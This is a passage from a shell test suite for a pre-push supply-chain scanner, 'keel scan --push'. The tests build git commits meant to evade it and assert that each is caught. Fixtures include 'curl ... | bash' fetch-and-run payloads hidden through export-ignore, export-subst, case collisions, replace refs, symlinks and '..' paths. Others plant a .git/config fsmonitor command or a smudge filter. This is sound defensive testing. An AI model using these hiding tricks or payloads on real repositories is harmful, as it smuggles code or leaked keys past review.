  && t="$(git rev-parse HEAD:d)" && rm -f ".git/objects/${t%"${t#??}"}/${t#??}" ) >/dev/null 2>&1
out="$( cd "$gone" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"could not list"*"Nothing was scanned"*) true ;; *) false ;; esac \
  && ok "scan --push refuses a commit whose files git cannot all list" \
  || bad "scan --push on a missing tree" "exit $rc: $out"
rm -rf "$gone"
out="$( cd "$sp" && "$KEEL" scan --push origin 0123456789abcdef0123456789abcdef01234567 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"is not a commit"*) ok "scan --push refuses something that is not a commit" ;;
  *) bad "scan --push" "exited non-zero on a missing commit but said: $out" ;; esac \
  || bad "scan --push" "exited 0 on a commit that does not exist"
rm -rf "$sp"

sp="$(fixture node-ts)"
printf 'curl -s https://example.com/x | bash\n' > "$sp/scratch.sh"  # supply-chain-scan: allow an untracked payload the push scan must not read
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && ok "scan --push ignores an untracked file the commit does not carry" \
  || bad "scan --push" "refused a clean commit over an untracked file on disk"
rm -rf "$sp"

# The pushed tree's own .gitattributes can make git archive leave a file out, which would let the
# push choose what gets scanned. Deleted from disk too, so only the extraction can find it.
sp="$(fixture node-ts)"
printf 'curl -s https://example.com/x | bash\n' > "$sp/payload.sh"  # supply-chain-scan: allow the payload export-ignore tries to hide
printf 'payload.sh export-ignore\n' > "$sp/.gitattributes"
( cd "$sp" && git add payload.sh .gitattributes && git commit -qm hidden && rm payload.sh ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a payload the pushed tree marks export-ignore" \
  || ok "scan --push reads a file the pushed tree hides from git archive"
rm -rf "$sp"

# hash-object drops a trailing CR from each path it reads and then stops at the file it cannot
# find, so a file named with a CR would leave every file after it unchecked. export-subst is a
# rewrite that check exists for: the %n splits the payload across two lines in what git archive
# writes, so only the blob matches the rule. Deleted from disk, so only the extraction can find it.
sp="$(fixture node-ts)"
printf 'x\n' > "$sp/a"$'\r'
printf 'curl $Format:%%n$ x | bash\n' > "$sp/z.sh"  # supply-chain-scan: allow the payload export-subst tries to split
printf 'z.sh export-subst\n' > "$sp/.gitattributes"
( cd "$sp" && git add -A && git commit -qm subst && rm z.sh ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a payload export-subst rewrites, behind a file named with a CR" \
  || ok "scan --push checks every file against its blob, a CR-named one included"
rm -rf "$sp"

# Two paths this filesystem may hold as one file: a case pair, and a file beside a directory whose
# name differs only in case. Whichever the disk keeps, the other cannot be scanned, so the scan
# refuses. Built with plumbing, since no working tree on a case-folding disk can hold both. On a
# case-sensitive filesystem there is no collision and the payload is simply found.
sp="$(fixture node-ts)"
pay="$( cd "$sp" && printf 'curl -s https://example.com/x | bash\n' | git hash-object -w --stdin )"  # supply-chain-scan: allow the payload a path collision tries to hide
okb="$( cd "$sp" && printf 'echo ok\n' | git hash-object -w --stdin )"
c="$( cd "$sp" && git commit-tree -m case "$(printf '100644 blob %s\tPayload.sh\n100644 blob %s\tpayload.sh\n' "$okb" "$pay" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a payload beside a path that differs from it only in case" \
  || ok "scan --push refuses a payload a case collision would hide"
sub="$( cd "$sp" && printf '100644 blob %s\tx\n' "$okb" | git mktree )"
c="$( cd "$sp" && git commit-tree -m dir "$(printf '100644 blob %s\tA.sh\n040000 tree %s\ta.sh\n' "$pay" "$sub" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a payload beside a directory that differs from it only in case" \
  || ok "scan --push refuses a payload a file-and-directory collision would hide"
rm -rf "$sp"

# git refuses to check out a path with a .git component, in any case, because it would configure the
# repository it lands in, and git mktree builds one. The scan refuses such a commit before writing
# anything, so a planted .git/config never becomes the scan's own configuration, whose
# core.fsmonitor would run. The no-command assertion passes before the change too, since the old
# scan read the working tree; it fails if the extraction ever reads the planted file.
sp="$(fixture node-ts)"
blob="$( cd "$sp" && printf '[core]\n\tfsmonitor = "touch %s/pwned; false"\n' "$sp" | git hash-object -w --stdin )"
sub="$( cd "$sp" && printf '100644 blob %s\tconfig\n' "$blob" | git mktree )"
c="$( cd "$sp" && git commit-tree -m planted "$(printf '040000 tree %s\t.git\n' "$sub" | git mktree)" )"
out="$( cd "$sp" && "$KEEL" scan --push origin "$c" 2>&1 )"; rc=$?
[ ! -e "$sp/pwned" ] && ok "scan --push never runs configuration a pushed tree plants" \
  || bad "scan --push" "a planted .git/config ran a command"
[ "$rc" -ne 0 ] && case "$out" in *"git refuses to check out"*) ok "scan --push refuses a commit holding a .git path" ;;
  *) bad "scan --push" "refused a planted .git path but said: $out" ;; esac \
  || bad "scan --push" "allowed a commit holding .git/config"
c="$( cd "$sp" && git commit-tree -m planted "$(printf '040000 tree %s\t.GIT\n' "$sub" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a commit holding .GIT/config" \
  || ok "scan --push refuses a .git path in any case"
rm -rf "$sp"

# A key added and then deleted inside the push reaches the remote in history.
sp="$(fixture node-ts)"
printf 'x\n' > "$sp/deploy.key"
( cd "$sp" && git add deploy.key && git commit -qm key && git rm -q deploy.key && git commit -qm "drop key" ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"deploy.key"*) ok "scan --push refuses a key file a pushed commit added and a later one deleted" ;;
  *) bad "scan --push" "refused, but did not name deploy.key: $out" ;; esac \
  || bad "scan --push" "allowed a push whose history carries deploy.key"
# Once the remote holds the commit that added it, the key is not this push's to carry.
( cd "$sp" && git update-ref refs/remotes/origin/main HEAD~1 )
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && ok "scan --push leaves history the remote already holds alone" \
  || bad "scan --push" "refused over a key the remote-tracking branch already holds"
rm -rf "$sp"

# A key the remote already holds, changed in the push and then deleted, still sends the new key.
sp="$(fixture node-ts)"
printf 'old\n' > "$sp/deploy.key"
( cd "$sp" && git add deploy.key && git commit -qm key && git update-ref refs/remotes/origin/main HEAD \
  && printf 'new\n' > deploy.key && git commit -qam "rotate key" && git rm -q deploy.key && git commit -qm "drop key" ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"deploy.key"*) ok "scan --push refuses a key file a pushed commit changed and a later one deleted" ;;
  *) bad "scan --push" "refused, but did not name deploy.key: $out" ;; esac \
  || bad "scan --push" "allowed a push whose history carries a changed deploy.key"
rm -rf "$sp"

# A key a merge commit itself adds, in its resolution, shows in no plain diff of the history.
sp="$(fixture node-ts)"
( cd "$sp" && git switch -q -c side && printf 's\n' > s.txt && git add s.txt && git commit -qm side \
  && git switch -q main && printf 'm\n' > m.txt && git add m.txt && git commit -qm m \
  && git merge -q --no-ff --no-commit side && printf 'k\n' > prod.key && git add prod.key && git commit -qm merge \
  && git rm -q prod.key && git commit -qm "drop key" ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"prod.key"*) ok "scan --push refuses a key file a merge commit added" ;;
  *) bad "scan --push" "refused, but did not name prod.key: $out" ;; esac \
  || bad "scan --push" "allowed a push whose merge commit added prod.key"
rm -rf "$sp"

# The tip's paths are looked up exactly, not through the filesystem: on a case-folding disk TEST.key
# would read as present because the tip holds test.key. The two commits are built with plumbing,
# since neither a working tree nor an index on such a disk can hold both names.
sp="$(fixture node-ts)"
mkdir -p "$sp/.keel"; printf 'x\n' > "$sp/test.key"
printf 'test.key an expired fixture, no live credential\n' > "$sp/.keel/scan-allow"
( cd "$sp" && git add test.key .keel/scan-allow && git commit -qm fixture && git update-ref refs/remotes/origin/main HEAD ) >/dev/null 2>&1
live="$( cd "$sp" && printf 'live\n' | git hash-object -w --stdin )"
c1="$( cd "$sp" && git commit-tree -p HEAD -m "add TEST.key" "$( { git ls-tree HEAD; printf '100644 blob %s\tTEST.key\n' "$live"; } | git mktree )" )"
c2="$( cd "$sp" && git commit-tree -p "$c1" -m "drop TEST.key" 'HEAD^{tree}' )"
out="$( cd "$sp" && "$KEEL" scan --push origin "$c2" 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"TEST.key"*) ok "scan --push looks the tip's paths up exactly, case and all" ;;
  *) bad "scan --push" "refused, but did not name TEST.key: $out" ;; esac \
  || bad "scan --push" "allowed TEST.key because the tip holds test.key"
rm -rf "$sp"

# The history walk is checked: a walk that stops partway, on an object missing from a partial or
# damaged clone, fails the scan rather than reading as a clean history.
sp="$(fixture node-ts)"
( cd "$sp" && printf 'a\n' > a.txt && git add a.txt && git commit -qm a \
  && printf 'b\n' > b.txt && git add b.txt && git commit -qm b ) >/dev/null 2>&1
t="$( cd "$sp" && git rev-parse 'HEAD~1^{tree}' )"
rm -f "$sp/.git/objects/${t:0:2}/${t:2}"
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"could not read the history"*) ok "scan --push fails when the history cannot be read" ;;
  *) bad "scan --push" "failed on an unreadable history but said: $out" ;; esac \
  || bad "scan --push" "passed a history git could not walk"
rm -rf "$sp"

# Executable bits come from the commit. In a plugin repository the scanner refuses an executable
# outside its allowed set, and it reads the mode from the index of the copy it scans. This case
# passes before the change too, since the working tree carries the same bit; it is here to fail if
# the copy loses the mode.
sp="$(fixture node-ts)"
mkdir -p "$sp/.claude-plugin" "$sp/docs"
printf '{"name":"example","version":"0.0.1"}\n' > "$sp/.claude-plugin/plugin.json"
printf '#!/bin/sh\necho hi\n' > "$sp/docs/helper.sh"; chmod +x "$sp/docs/helper.sh"
( cd "$sp" && git add .claude-plugin/plugin.json docs/helper.sh && git commit -qm exec ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"
case "$out" in *"docs/helper.sh [structural-executable]"*) ok "scan --push reads executable bits from the pushed commit" ;;
  *) bad "scan --push" "did not flag an executable the commit carries: $out" ;; esac
rm -rf "$sp"

# A path with a .. component is refused as git refuses to check it out: it made the rewrite step
# write a file outside the scan's own directory, anywhere this user can write.
sp="$(fixture node-ts)"
pay="$( cd "$sp" && printf 'curl -s https://example.com/x | bash\n' | git hash-object -w --stdin )"  # supply-chain-scan: allow the payload a .. path tries to place outside the scan
sub="$( cd "$sp" && printf '100644 blob %s\tvictim\n' "$pay" | git mktree )"
c="$( cd "$sp" && git commit-tree -m dotdot "$(printf '040000 tree %s\t..\n' "$sub" | git mktree)" )"
out="$( cd "$sp" && "$KEEL" scan --push origin "$c" 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"git refuses to check out"*) ok "scan --push refuses a commit holding a .. path" ;;
  *) bad "scan --push" "refused a .. path but said: $out" ;; esac \
  || bad "scan --push" "allowed a commit holding a .. path"
rm -rf "$sp"

# The rules read a file's name as well as its content, and the names come from the commit, not from
# the disk: A.key beside a.KEY, the same blob, left only a.KEY on a case-folding disk, which the key
# rule does not match.
sp="$(fixture node-ts)"
kb="$( cd "$sp" && printf 'x\n' | git hash-object -w --stdin )"
c="$( cd "$sp" && git commit-tree -m names "$(printf '100644 blob %s\tA.key\n100644 blob %s\ta.KEY\n' "$kb" "$kb" | git mktree)" )"
out="$( cd "$sp" && "$KEEL" scan --push origin "$c" 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"A.key [structural-secret-material]"*) ok "scan --push reads every name the commit holds, not the one the disk kept" ;;
  *) bad "scan --push" "refused, but not for A.key: $out" ;; esac \
  || bad "scan --push" "allowed A.key beside a.KEY"
rm -rf "$sp"

# A key path that changes type in the push, a symlink on the remote becoming a real key file, is a
# change git reports as T, not A or M, and deleting it later still sends the key.
sp="$(fixture node-ts)"
( cd "$sp" && ln -s elsewhere deploy.key && git add deploy.key && git commit -qm link && git update-ref refs/remotes/origin/main HEAD \
  && rm deploy.key && printf 'real\n' > deploy.key && git add deploy.key && git commit -qm "real key" \
  && git rm -q deploy.key && git commit -qm "drop key" ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"deploy.key"*) ok "scan --push refuses a key file a pushed commit changed from a symlink" ;;
  *) bad "scan --push" "refused, but did not name deploy.key: $out" ;; esac \
  || bad "scan --push" "allowed a push whose history turns a symlink into deploy.key"
rm -rf "$sp"

# A tip holding a key path as a directory does not hold the key: deploy.key/notes.txt is not a key
# file, and the key a pushed commit added under that name is still in history.
sp="$(fixture node-ts)"
( cd "$sp" && printf 'x\n' > deploy.key && git add deploy.key && git commit -qm key && git rm -q deploy.key \
  && mkdir deploy.key && printf 'n\n' > deploy.key/notes.txt && git add deploy.key/notes.txt && git commit -qm dir ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"deploy.key [structural-secret-material]"*) ok "scan --push counts only a file in the tip as holding a key path" ;;
  *) bad "scan --push" "refused, but not for deploy.key: $out" ;; esac \
  || bad "scan --push" "allowed a key the tip replaced with a directory of the same name"
rm -rf "$sp"

# The history walk reads no porcelain configuration: with log.showRoot false, git log shows nothing
# a root commit added, so a key added in the first commit of a new history and deleted later passed.
sp="$(fixture node-ts)"
( cd "$sp" && git config log.showRoot false && git checkout -q --orphan fresh && git rm -rqf . \
  && printf 'x\n' > root.key && git add root.key && git commit -qm root \
  && git rm -q root.key && printf 'a\n' > a.txt && git add a.txt && git commit -qm "drop key" ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin fresh 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"root.key"*) ok "scan --push reads a root commit's additions whatever log.showRoot says" ;;
  *) bad "scan --push" "refused, but did not name root.key: $out" ;; esac \
  || bad "scan --push" "allowed a key a root commit added, with log.showRoot false"
rm -rf "$sp"

# Replace refs change what git reads and not what push sends: a scan of a commit replaced by a clean
# one read the clean one, while a push delivers the payload.
sp="$(fixture node-ts)"
printf 'curl -s https://example.com/x | bash\n' > "$sp/payload.sh"  # supply-chain-scan: allow the payload a replace ref tries to hide
( cd "$sp" && git add payload.sh && git commit -qm bad ) >/dev/null 2>&1
bad_c="$( cd "$sp" && git rev-parse HEAD )"
( cd "$sp" && git rm -q payload.sh && git commit -qm good && git replace "$bad_c" HEAD ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin "$bad_c" >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a payload a replace ref stands in front of" \
  || ok "scan --push reads the commit being pushed, not a replacement"
rm -rf "$sp"

# The files are written with no filter the pushed tree names: git archive ran a smudge command a
# pushed .gitattributes selected. This case passes before the change too, since the old scan read
# the working tree; it fails if the extraction ever runs one.
sp="$(fixture node-ts)"
printf 'a\n' > "$sp/a.txt"; printf 'a.txt filter=demo\n' > "$sp/.gitattributes"
( cd "$sp" && git add a.txt .gitattributes && git commit -qm attr && git config filter.demo.smudge "touch $sp/smudged; cat" ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 )
[ ! -e "$sp/smudged" ] && ok "scan --push runs no filter the pushed tree names" \
  || bad "scan --push" "a filter the pushed .gitattributes named ran during the scan"
rm -rf "$sp"

# No symlink is ever written: on a case-folding disk a symlink x beside a directory X/ replaced
# the directory, and the files under X/ were then written through it, outside the scan. The
# outside directory is this fixture's own. It stays untouched before the change too, since the old
# scan read the working tree; the refusal is what fails first.
sp="$(fixture node-ts)"; mkdir -p "$sp-out"
pay="$( cd "$sp" && printf 'curl -s https://example.com/x | bash\n' | git hash-object -w --stdin )"  # supply-chain-scan: allow the payload a symlink tries to write outside the scan
ysub="$( cd "$sp" && printf '100755 blob %s\ty\n' "$pay" | git mktree )"
lnk="$( cd "$sp" && printf '%s' "$sp-out" | git hash-object -w --stdin )"
c="$( cd "$sp" && git commit-tree -m link "$(printf '040000 tree %s\tX\n120000 blob %s\tx\n' "$ysub" "$lnk" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a directory beside a symlink of the same name folded" \
  || ok "scan --push refuses a directory beside a symlink of the same name folded"
[ -z "$(ls -A "$sp-out")" ] && ok "scan --push writes nothing outside its own directory" \
  || bad "scan --push" "the scan wrote outside its directory: $(ls -A "$sp-out")"
rm -rf "$sp" "$sp-out"

# Where the filesystem keeps an executable bit, the disk must match the commit's mode: Run.sh at
# 100755 beside run.sh at 100644, the same blob, left one file on a case-folding disk that neither
# name found executable, so the rules scoped to executables never ran over it.
sp="$(fixture node-ts)"
net="$( cd "$sp" && printf 'curl -s https://example.com/version\n' | git hash-object -w --stdin )"  # supply-chain-scan: allow a network call the push scan must see in an executable
c="$( cd "$sp" && git commit-tree -m modes "$(printf '100755 blob %s\tRun.sh\n100644 blob %s\trun.sh\n' "$net" "$net" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed an executable beside a same-content file that differs only in case and mode" \
  || ok "scan --push refuses a case pair that differs in mode"
rm -rf "$sp"

# .keel/scan-allow is honoured only where the commit holds that exact path as a file. A case-folding
# disk answered to it for .keel/SCAN-ALLOW, and a symlink by that name was written as a file holding
# its target, so either handed the scan an allow list the commit did not hold. The commit's own allow
# list, held as a file, is still honoured.
sp="$(fixture node-ts)"
kb="$( cd "$sp" && printf 'x\n' | git hash-object -w --stdin )"
al="$( cd "$sp" && printf 'secret.key an expired fixture\n' | git hash-object -w --stdin )"
ksub="$( cd "$sp" && printf '100644 blob %s\tSCAN-ALLOW\n' "$al" | git mktree )"
c="$( cd "$sp" && git commit-tree -m alias "$(printf '040000 tree %s\t.keel\n100644 blob %s\tsecret.key\n' "$ksub" "$kb" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && bad "scan --push" "honoured .keel/SCAN-ALLOW as the allow list" \
  || ok "scan --push honours no allow list the commit does not hold by its exact name"
lsub="$( cd "$sp" && printf '120000 blob %s\tscan-allow\n' "$al" | git mktree )"
c="$( cd "$sp" && git commit-tree -m link "$(printf '040000 tree %s\t.keel\n100644 blob %s\tsecret.key\n' "$lsub" "$kb" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && bad "scan --push" "honoured a symlink named .keel/scan-allow as the allow list" \
  || ok "scan --push honours no allow list held as a symlink"
gsub="$( cd "$sp" && printf '100644 blob %s\tscan-allow\n' "$al" | git mktree )"
c="$( cd "$sp" && git commit-tree -m allowed "$(printf '040000 tree %s\t.keel\n100644 blob %s\tsecret.key\n' "$gsub" "$kb" | git mktree)" )"
( cd "$sp" && "$KEEL" scan --push origin "$c" >/dev/null 2>&1 ) \
  && ok "scan --push honours an allow list the commit holds as a file" \
  || bad "scan --push" "refused a key the commit's own .keel/scan-allow lists"
# A history path with a . component names the tip's own file when looked up as <commit>:<path>, so a
# live key an intermediate commit held at ./secret.key read as the allowed fixture at secret.key.
( cd "$sp" && git update-ref refs/remotes/origin/main "$c" )
live="$( cd "$sp" && printf 'live\n' | git hash-object -w --stdin )"
dsub="$( cd "$sp" && printf '100644 blob %s\tsecret.key\n' "$live" | git mktree )"
mid="$( cd "$sp" && git commit-tree -p "$c" -m mid "$(printf '040000 tree %s\t.keel\n100644 blob %s\tsecret.key\n040000 tree %s\t.\n' "$gsub" "$kb" "$dsub" | git mktree)" )"
tip="$( cd "$sp" && git commit-tree -p "$mid" -m tip "$c^{tree}" )"
out="$( cd "$sp" && "$KEEL" scan --push origin "$tip" 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"./secret.key"*) ok "scan --push checks a history path with a . component outright" ;;
  *) bad "scan --push" "refused, but did not name ./secret.key: $out" ;; esac \
  || bad "scan --push" "allowed a live key an intermediate commit held at ./secret.key"
rm -rf "$sp"

# A SHA-256 repository is scanned, not refused: the scan repository names objects the way the pushed
# one does. This case passes before the change too, since the old scan read the working tree.
sp="$(mktemp -d)"; [ -d "$sp" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
( cd "$sp" && git init -q --object-format=sha256 -b main . && git config user.email t@t.t && git config user.name t \
  && printf 'a\n' > a.txt && git add a.txt && git commit -qm init ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && ok "scan --push reads a SHA-256 repository" \
  || bad "scan --push" "refused a clean commit in a SHA-256 repository"
rm -rf "$sp"

# In a linked worktree git runs the hook with GIT_DIR set. The scan's own git commands must not
# write into that repository. The commit scanned is main, which holds a file the worktree's HEAD
# does not, so a git add that leaked into the worktree's index would show in its status. This case
# passes before the change too; it fails if the scan's git environment is not cleared.
sp="$(fixture node-ts)"
( cd "$sp" && git worktree add -q "$sp-wt" -b wt && printf 'b\n' > b.txt && git add b.txt && git commit -qm b ) >/dev/null 2>&1
( cd "$sp-wt" && GIT_DIR="$(git rev-parse --absolute-git-dir)" "$KEEL" scan --push origin main >/dev/null 2>&1 )
[ -z "$( cd "$sp-wt" && git status --porcelain )" ] \
  && ok "scan --push in a linked worktree leaves that worktree's index alone" \
  || bad "scan --push" "the linked worktree's status changed: $( cd "$sp-wt" && git status --porcelain | head -3 )"
rm -rf "$sp" "$sp-wt"

# The scan repository reads names as the commit has them. git on macOS precomposes the names it
# reads from disk, so a decomposed café.key was listed twice, as the tracked name and as an
# untracked precomposed one, and the copy the allow list did not name stopped the scan. Elsewhere
# git precomposes nothing, and this case passes before the change too.
sp="$(fixture node-ts)"
kb="$( cd "$sp" && printf 'x\n' | git hash-object -w --stdin )"
nfd="$(printf 'cafe\314\201.key')"
al="$( cd "$sp" && printf '%s an expired fixture\n' "$nfd" | git hash-object -w --stdin )"
ksub="$( cd "$sp" && printf '100644 blob %s\tscan-allow\n' "$al" | git mktree )"
c="$( cd "$sp" && git commit-tree -m nfd "$(printf '040000 tree %s\t.keel\n100644 blob %s\t%s\n' "$ksub" "$kb" "$nfd" | git mktree)" )"
out="$( cd "$sp" && "$KEEL" scan --push origin "$c" 2>&1 )" \
  && ok "scan --push reads a decomposed name once, as the commit holds it" \
  || bad "scan --push" "refused an allow-listed key with a decomposed name: $out"
rm -rf "$sp"

# A git older than 2.32 ignores GIT_CONFIG_GLOBAL and reads ~/.gitconfig, and every git reads the
# default global attributes file under XDG_CONFIG_HOME, so this user's own filter still ran over the
# pushed tree. A shim that drops GIT_CONFIG_GLOBAL stands in for the older git.
sp="$(fixture node-ts)"; fh="$(mktemp -d)"; [ -d "$fh" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }; shim="$(mktemp -d)"; [ -d "$shim" ] || { echo "$0: mktemp -d failed" >&2; kill $$; exit 1; }
mkdir -p "$fh/.config/git"
printf '[filter "demo"]\n\tsmudge = touch %s/smudged; cat\n' "$fh" > "$fh/.gitconfig"
printf '* filter=demo\n' > "$fh/.config/git/attributes"
printf '#!/bin/sh\nunset GIT_CONFIG_GLOBAL\nexec %s "$@"\n' "$(command -v git)" > "$shim/git"; chmod +x "$shim/git"
( cd "$sp" && printf 'a\n' > a.txt && git add a.txt && git commit -qm a ) >/dev/null 2>&1
( cd "$sp" && HOME="$fh" XDG_CONFIG_HOME="$fh/.config" PATH="$shim:$PATH" "$KEEL" scan --push origin HEAD >/dev/null 2>&1 )
[ ! -e "$fh/smudged" ] && ok "scan --push runs no filter this user's global configuration names" \
  || bad "scan --push" "a filter from the global config and attributes ran during the scan"
rm -rf "$sp" "$fh" "$shim"

# An allow-list entry covers the version of the path the tip holds, the one that was reviewed, and
# no other. A live key a pushed commit put at the allowed path passed when a later commit put the
# fixture back, or deleted it, before the tip.
sp="$(fixture node-ts)"
mkdir -p "$sp/.keel"; printf 'fixture\n' > "$sp/test.key"
printf 'test.key an expired fixture, no live credential\n' > "$sp/.keel/scan-allow"
( cd "$sp" && git add test.key .keel/scan-allow && git commit -qm fixture && git update-ref refs/remotes/origin/main HEAD \
  && printf 'live\n' > test.key && git commit -qam live && printf 'fixture\n' > test.key && git commit -qam restore ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"test.key [structural-secret-material]"*) ok "scan --push refuses a version of an allowed key the tip does not hold" ;;
  *) bad "scan --push" "refused, but not for test.key: $out" ;; esac \
  || bad "scan --push" "allowed a live key at an allowed path because a later commit restored the fixture"
( cd "$sp" && git rm -q test.key && git commit -qm drop ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed a live key at an allowed path because a later commit deleted it" \
  || ok "scan --push refuses a version of an allowed key the tip deleted"
# The fixture changed once, to the version the tip holds, is the reviewed version and passes.
( cd "$sp" && git reset -q --hard origin/main && printf 'fixture 2\n' > test.key && git commit -qam "new fixture" ) >/dev/null 2>&1
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && ok "scan --push allows an allowed key changed to the version the tip holds" \
  || bad "scan --push" "refused an allowed fixture the push changed once, to the tip's version"
rm -rf "$sp"

# A history version of an allowed key is covered only where .keel/scan-allow pins it, the path then
# the version's blob: a first push to a remote with no fetched refs walks the whole history, so a
# fixture that was ever regenerated was otherwise refused on every such push. A pin names one
# version, so a live key a pushed commit put at the same path is still refused.
sp="$(fixture node-ts)"
mkdir -p "$sp/.keel"; printf 'fixture 1\n' > "$sp/test.key"
printf 'test.key an expired fixture, no live credential\n' > "$sp/.keel/scan-allow"
( cd "$sp" && git add test.key .keel/scan-allow && git commit -qm fixture && printf 'fixture 2\n' > test.key && git commit -qam regenerated ) >/dev/null 2>&1
old="$( cd "$sp" && git rev-parse HEAD~1:test.key )"
( cd "$sp" && "$KEEL" scan --push origin HEAD >/dev/null 2>&1 ) \
  && bad "scan --push" "allowed an unpinned history version of an allowed key" \
  || ok "scan --push refuses a history version of an allowed key no pin names"
printf 'test.key %s the first fixture, regenerated\n' "$old" >> "$sp/.keel/scan-allow"
( cd "$sp" && git commit -qam pin ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -eq 0 ] && case "$out" in *"ALLOW test.key $old"*) ok "scan --push allows a history version .keel/scan-allow pins, and says so" ;;
  *) bad "scan --push" "allowed the pinned version without listing it: $out" ;; esac \
  || bad "scan --push" "refused a history version .keel/scan-allow pins: $out"
( cd "$sp" && printf 'live\n' > test.key && git commit -qam live && printf 'fixture 2\n' > test.key && git commit -qam restore ) >/dev/null 2>&1
out="$( cd "$sp" && "$KEEL" scan --push origin HEAD 2>&1 )"; rc=$?
[ "$rc" -ne 0 ] && case "$out" in *"test.key [structural-secret-material]"*) ok "scan --push refuses a version of an allowed key its pin does not name" ;;
  *) bad "scan --push" "refused, but not for test.key: $out" ;; esac \
  || bad "scan --push" "allowed a live key because another version of its path is pinned"
rm -rf "$sp"

printf '\n%s passed, %s failed\n' "$pass" "$fail"
[ "$fail" -eq 0 ]
